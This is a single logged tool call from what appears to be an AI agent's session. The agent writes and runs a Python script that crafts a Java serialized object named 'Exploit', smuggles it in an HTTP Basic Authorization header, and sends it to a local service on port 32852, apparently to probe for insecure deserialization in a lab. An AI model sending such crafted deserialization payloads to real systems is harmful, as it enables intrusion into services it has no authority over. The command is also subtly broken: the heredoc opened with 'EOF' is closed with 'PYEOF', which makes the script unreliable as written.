# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"cat \u003c\u003c 'EOF' \u003e /tmp/gen_exp.py\nimport base64, socket\n\n# Build: [magic, version, TC_OBJECT, TC_CLASSDESC, \"Exploit\", serialVersionUID, flags=SC_SERIALIZABLE, no fields, TC_ENDBLOCKDATA, TC_NULL]\ndef class_desc(name):\n    b=name.encode()\n    return (b'\\x72'+len(b).to_bytes(2,'big')+b+ b'\\x00\\x00\\x00\\x00\\x00\\x00\\x00\\x00' + b'\\x02' + b'\\x00\\x00\\x78\\x70')\n\npayload = (b'\\xac\\xed\\x00\\x05'\n           + b'\\x73'  # TC_OBJECT\n           + class_desc('Exploit'))\n\nb64=base64.b64encode(payload).decode()\np=f'GET / HTTP/1.1\\r\\nHost: 127.0.0.1:32852\\r\\nAuthorization: Basic {b64}\\r\\n\\r\\n'\ns=socket.create_connection(('127.0.0.1',32852),5)\ns.sendall(p.encode())\nprint(s.recv(2000).decode('latin1')[:200])\ns.close()\nPYEOF\npython3 /tmp/gen_exp.py","timeout":30},"identifier":"gen_exploit_ser_payload"}
```

